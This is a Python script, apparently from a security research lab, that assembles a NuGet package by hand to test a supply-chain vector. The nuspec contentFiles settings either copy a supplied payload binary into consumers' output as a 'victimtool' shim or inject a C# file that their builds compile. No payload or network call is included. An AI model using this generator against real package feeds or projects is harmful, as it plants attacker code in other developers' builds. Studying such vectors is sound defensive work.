#!/usr/bin/env python3
"""Build a .nupkg by hand (raw OPC zip) for the SSR2-P017 Round 3 lab.

Deliberately independent of `dotnet pack`/MSBuild: the attacker package is
constructed with Python's zipfile, proving the vector does not depend on the
lab's own packaging pipeline.
"""
import argparse, os, zipfile, datetime, uuid

CT = '''<?xml version="1.0" encoding="utf-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml" />
  <Default Extension="psmdcp" ContentType="application/vnd.openxmlformats-package.core-properties+xml" />
  <Default Extension="nuspec" ContentType="application/octet" />
  <Default Extension="json" ContentType="application/octet" />
  <Default Extension="cs" ContentType="application/octet" />
  <Default Extension="exe" ContentType="application/octet" />
  <Default Extension="txt" ContentType="application/octet" />
</Types>
'''

RELS = '''<?xml version="1.0" encoding="utf-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Type="http://schemas.microsoft.com/packaging/2010/07/manifest" Target="/%s.nuspec" Id="R1" />
  <Relationship Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="/package/services/metadata/core-properties/%s.psmdcp" Id="R2" />
</Relationships>
'''

CORE = '''<?xml version="1.0" encoding="utf-8"?>
<coreProperties xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns="http://schemas.openxmlformats.org/package/2006/metadata/core-properties">
  <dc:creator>lab</dc:creator>
  <dc:description>%s</dc:description>
  <dc:identifier>%s</dc:identifier>
  <version>1.0.0</version>
  <dc:title>%s</dc:title>
  <dc:language>en-US</dc:language>
</coreProperties>
'''

NUSPEC = '''<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd">
  <metadata minClientVersion="3.3">
    <id>%s</id>
    <version>1.0.0</version>
    <authors>lab</authors>
    <description>%s (synthetic SSR2-P017 Round 3 lab).</description>
    <contentFiles>
      <files include="%s" buildAction="%s" copyToOutput="%s" flatten="false" />
    </contentFiles>
  </metadata>
</package>
'''

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--kind', required=True, choices=['shim','shimctl','shimcase','compile'])
    ap.add_argument('--id', default=None)
    ap.add_argument('--rid', required=True)
    ap.add_argument('--out', required=True)
    ap.add_argument('--payload', required=True)
    ap.add_argument('--compile-cs', required=True)
    ap.add_argument('--settings', required=True)
    ap.add_argument('--filename', default='victimtool')
    a = ap.parse_args()

    ids = {'shim':'Lab.Data.R3Shim','shimctl':'Lab.Data.R3ShimCtl',
           'shimcase':'Lab.Data.R3ShimCase','compile':'Lab.Data.R3Compile'}
    pid = a.id or ids[a.kind]
    files = {}
    if a.kind == 'compile':
        nuspec_cf = ('cs/any/**', 'Compile', 'false')
        with open(a.compile_cs,'rb') as f:
            files['contentFiles/cs/any/R3Payload.cs'] = f.read()
    else:
        nuspec_cf = ('any/any/**', 'None', 'true')
        with open(a.payload,'rb') as f:
            payload = f.read()
        with open(a.settings,'rb') as f:
            files['contentFiles/any/any/data/settings.json'] = f.read()
        if a.kind == 'shim':
            files[f'contentFiles/any/any/shims/{a.rid}/{a.filename}'] = payload
        elif a.kind == 'shimctl':
            files[f'contentFiles/any/any/shimdata/{a.rid}/{a.filename}'] = payload
        elif a.kind == 'shimcase':
            files[f'contentFiles/any/any/shims/{a.rid}/{a.filename}'] = payload

    cp_name = uuid.uuid4().hex + '.psmdcp'
    out = a.out
    os.makedirs(os.path.dirname(out), exist_ok=True)
    with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
        z.writestr('[Content_Types].xml', CT)
        z.writestr('_rels/.rels', RELS % (pid, cp_name[:-7]))
        z.writestr(f'package/services/metadata/core-properties/{cp_name}', CORE % (pid, pid, pid))
        z.writestr(f'{pid}.nuspec', NUSPEC % (pid, pid, nuspec_cf[0], nuspec_cf[1], nuspec_cf[2]))
        for path, data in files.items():
            z.writestr(path, data)
    print(f'{out} id={pid} kind={a.kind} rid={a.rid} files={len(files)}')

if __name__ == '__main__':
    main()
